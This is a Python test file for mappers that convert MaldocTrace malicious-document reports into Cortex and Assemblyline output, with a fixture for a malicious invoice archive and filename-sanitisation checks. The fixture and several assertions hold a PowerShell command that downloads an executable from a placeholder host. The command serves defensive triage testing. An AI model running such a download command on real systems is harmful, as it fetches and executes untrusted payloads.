"""Tests of the report mappers of the Cortex analyzer and the Assemblyline
service. They need neither platform:

    python -m unittest discover -s integrations -p "test_*.py"
"""
import os
import sys
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(HERE, "cortex", "MaldocTrace"))
sys.path.insert(0, os.path.join(HERE, "assemblyline"))

import maldoctrace_map as mm  # noqa: E402
import maldoctrace_report as mr  # noqa: E402

REPORT = {
    "verdict": "malicious",
    "risk_score": 100,
    "verdict_reasons": ["+60 downloads and runs a file"],
    "format": "zip",
    "status": "complete",
    "tool_version": "1.1.0",
    "schema_version": "1.11.0",
    "file": {"name": "invoice.zip", "sha256": "aa" * 32},
    "indicators": [{"type": "sha256", "value": "bb" * 32}],
    "children": [
        {
            "source": "archive_member",
            "name": "invoice.doc",
            "report": {
                "verdict": "malicious",
                "format": "cfb",
                "file": {"name": "invoice.doc", "sha256": "bb" * 32},
                "code_similarity": {"hash": "cc" * 32, "simhash": "00ff00ff00ff00ff"},
                "commands": [
                    {"kind": "powershell", "command_line": "powershell -c iwr http://example.com/a.exe", "attack": ["T1059.001"]}
                ],
                "static_findings": [
                    {"kind": "auto_exec", "severity": "medium", "detail": "AutoOpen runs on open", "attack": ["T1204.002"]}
                ],
                "decoded_payloads": [{"kind": "PowerShell script", "language": "PowerShell", "size": 40, "sha256": "dd" * 32}],
                "indicators": [
                    {"type": "url", "value": "http://example.com/a.exe"},
                    {"type": "domain", "value": "example.com"},
                    {"type": "ipv4", "value": "192.0.2.7"},
                    {"type": "url", "value": "http://example.com/a.exe"},
                    {"type": "command", "value": "powershell -c iwr http://example.com/a.exe"},
                ],
            },
        }
    ],
}


class CortexMapping(unittest.TestCase):
    def test_safe_name(self):
        # The extension is kept (a script is recognised by it) and the name
        # cannot leave the directory.
        for name, want in (("invoice.vbs", "invoice.vbs"), ("..\\..\\x/../a.js", "a.js"), ("a\x00b:c.hta", "a_b_c.hta"),
                           ("..", "file"), ("", "file"), (None, "file")):
            self.assertEqual(mr.safe_name(name), want)
            self.assertEqual(mm.safe_name(name), "input_" + want)

    def test_indicators_cover_inner_files_once(self):
        got = mr.indicators(REPORT)
        self.assertEqual(got, [("hash", "bb" * 32), ("url", "http://example.com/a.exe"),
                               ("domain", "example.com"), ("ip", "192.0.2.7")])
        self.assertEqual(len(mr.indicators(REPORT, limit=2)), 2)

    def test_taxonomies(self):
        self.assertEqual(mr.taxonomies(REPORT), [("malicious", "Verdict", "malicious (100/100)"),
                                                 ("malicious", "Commands", "1"), ("info", "Indicators", "4")])
        self.assertEqual(mr.taxonomies({"verdict": "clean", "risk_score": 0}), [("safe", "Verdict", "clean (0/100)")])
        self.assertEqual(mr.taxonomies({})[0][0], "info")

    def test_condensed(self):
        c = mr.condensed(REPORT)
        self.assertEqual(c["attack"], ["T1059.001", "T1204.002"])
        self.assertEqual(c["commands"][0]["file"], "invoice.doc")
        self.assertEqual(c["inner_files"], [{"name": "invoice.doc", "format": "cfb", "verdict": "malicious", "sha256": "bb" * 32}])
        self.assertEqual(len(c["decoded_payloads"]), 1)


class AssemblylineMapping(unittest.TestCase):
    def test_sections(self):
        s = {x["title"].split(":")[0].split(" (")[0]: x for x in mm.sections(REPORT)}
        self.assertEqual(sorted(s), ["Decoded payloads", "Indicators", "MaldocTrace verdict", "Recovered commands", "Static findings"])
        self.assertEqual(s["MaldocTrace verdict"]["heuristic"], mm.HEUR_MALICIOUS)
        self.assertEqual(s["MaldocTrace verdict"]["attack"], ["T1204.002"])
        self.assertEqual(s["Recovered commands"]["attack"], ["T1059.001"])
        self.assertIn(("dynamic.process.command_line", "powershell -c iwr http://example.com/a.exe"), s["Recovered commands"]["tags"])
        self.assertEqual(s["Indicators"]["tags"], [("network.static.uri", "http://example.com/a.exe"),
                                                   ("network.static.domain", "example.com"), ("network.static.ip", "192.0.2.7")])
        self.assertIn("invoice.zip > invoice.doc", s["Recovered commands"]["lines"][0])

    def test_clean_report_has_one_section_and_no_heuristic(self):
        got = mm.sections({"verdict": "clean", "risk_score": 0})
        self.assertEqual(len(got), 1)
        self.assertIsNone(got[0]["heuristic"])


if __name__ == "__main__":
    unittest.main()
